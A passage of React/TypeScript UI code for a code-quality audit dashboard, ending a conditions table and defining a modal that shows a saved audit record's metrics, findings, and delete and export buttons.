          <thead><tr>{["Metric", "Status", "Value", "Operator", "Threshold"].map(label => <th key={label} scope="col" className="p-2">{label}</th>)}</tr></thead>
          <tbody>{evidence.conditions.map((row, index) => <tr key={`${row.metric}-${index}`} className="border-t border-navy-800">{[row.metric, row.status, row.value, row.operator, row.threshold].map((value, cell) => <td key={cell} className="p-2 break-all">{value ?? "Not supplied"}</td>)}</tr>)}</tbody>
        </table></div>
        {evidence.conditions.length === 0 && <p>No conditions supplied. Assessment coverage is unknown.</p>}
      </section>}
    </CardContent>
  </Card>;
}

function AuditInspectionModal({
  inspectingAudit,
  onClose,
  canAdmin,
  onDeleteAudit,
  onExportRecord,
  getSeverityBadge,
}: {
  inspectingAudit: PersistedAuditRecord;
  onClose: () => void;
  canAdmin: boolean;
  onDeleteAudit: (id: string) => Promise<void>;
  onExportRecord: () => void;
  getSeverityBadge: (severity: string) => React.ReactNode;
}) {
  const parsedIssues = parseSerializedAuditEntries(inspectingAudit.issuesJson);

  return (
    <Modal
      isOpen={Boolean(inspectingAudit)}
      onClose={onClose}
      title={`Audit Inspection: ${inspectingAudit.fileName}`}
    >
      <div className="space-y-4">
        <div className="p-3 rounded-lg bg-navy-950 border border-navy-800 flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <span
              className={`px-2 py-0.5 rounded text-[10px] font-bold uppercase ${
                inspectingAudit.qualityGate === "PASSED"
                  ? "bg-emerald-500/10 text-emerald-400 border border-emerald-500/20"
                  : "bg-rose-500/10 text-rose-400 border border-rose-500/20"
              }`}
            >
              Gate: {inspectingAudit.qualityGate}
            </span>
            {inspectingAudit.target && (
              <span className="text-xs text-brand-400 font-mono">
                Target: {inspectingAudit.target.name}
              </span>
            )}
          </div>
          <span className="text-xs text-slate-400">
            {new Date(inspectingAudit.analyzedAt).toLocaleString()}
          </span>
        </div>

        <div className="grid grid-cols-2 sm:grid-cols-4 gap-2 text-center">
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Lines of Code</div>
            <div className="text-sm font-bold font-mono text-white mt-0.5">
              {inspectingAudit.linesOfCode}
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Complexity</div>
            <div className="text-sm font-bold font-mono text-amber-400 mt-0.5">
              {inspectingAudit.cyclomaticComplexity}
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Technical Debt</div>
            <div className="text-sm font-bold font-mono text-amber-400 mt-0.5">
              {inspectingAudit.technicalDebtMin} min
            </div>
          </div>
          <div className="p-2.5 rounded bg-navy-950 border border-navy-800">
            <div className="text-[10px] text-slate-400 uppercase">Ratings (S/R/M)</div>
            <div className="text-sm font-bold font-mono text-emerald-400 mt-0.5">
              {inspectingAudit.securityRating} / {inspectingAudit.reliabilityRating} / {inspectingAudit.maintainabilityRating}
            </div>
          </div>
        </div>

        <div>
          <h4 className="text-xs font-semibold text-white uppercase tracking-wider mb-2">
            Recorded Findings &amp; Conditions
          </h4>
          <p className="mb-2 text-xs text-slate-400">Saved metadata only; original source and revision not verified. Full diagnostic details are not stored in new analyses.</p>
          {inspectingAudit.detailsAvailable === false && <p role="status" className="mb-2 text-xs text-amber-300">Some or all historical details are unavailable.</p>}
          {parsedIssues.length === 0 ? (
            <div className="text-center py-6 text-slate-500 text-xs bg-navy-950 rounded-lg border border-navy-800">
              No issue details returned. Review the recorded counts separately.
            </div>
          ) : (
            <div className="space-y-2 max-h-72 overflow-y-auto pr-1">
              {parsedIssues.map((iss: SerializedAuditEntry, idx: number) => {
                return (
                  <div
                    key={idx}
                    className="p-3 rounded-lg bg-navy-950 border border-navy-800 text-xs space-y-1.5"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <div className="flex items-center gap-2 flex-wrap">
                        {iss.severity && getSeverityBadge(iss.severity)}
                        {iss.ruleId && (
                          <span className="font-mono text-brand-400 font-bold">{iss.ruleId}</span>
                        )}
                        <span className="font-semibold text-white">
                          {iss.title || iss.metric || `Finding #${idx + 1}`}
                        </span>
                      </div>

                    </div>
                    {iss.message && (
                      <div className="text-slate-300 text-[11px]">{iss.message}</div>
                    )}
                    {iss.snippet && (
                      <pre className="p-2 rounded bg-navy-900 border border-navy-800 text-[10px] font-mono text-emerald-400 overflow-x-auto">
                        {iss.snippet}
                      </pre>
                    )}
                    {iss.actual !== undefined && (
                      <div className="text-[11px] text-slate-400">
                        Value: <span className="font-mono text-white">{String(iss.actual)}</span> (limit: {String(iss.threshold)}) &bull; Status: <span className={iss.passed ? "text-emerald-400 font-bold" : "text-rose-400 font-bold"}>{iss.passed ? "PASSED" : "FAILED"}</span>
                      </div>
                    )}
                  </div>
                );
              })}
            </div>
          )}
        </div>

        <div className="flex flex-wrap items-center justify-between gap-2 pt-3 border-t border-navy-800">
          {canAdmin ? (
            <Button
              variant="ghost"
              size="sm"
              onClick={() => onDeleteAudit(inspectingAudit.id)}
              className="text-xs text-rose-400 hover:text-rose-300 gap-1"
            >
              <Trash2 className="w-3.5 h-3.5" />
              Delete Audit
            </Button>
          ) : (
            <span className="text-[11px] text-slate-500 font-mono">Read-only inspection</span>
          )}
          <div className="flex items-center gap-2">
            <Button variant="outline" size="sm" onClick={onExportRecord} className="text-xs gap-1">
              <Download className="w-3.5 h-3.5" /> Record JSON
            </Button>
            <Button variant="primary" size="sm" onClick={onClose} className="text-xs">
              Close
            </Button>
          </div>
        </div>
      </div>
    </Modal>
  );
}
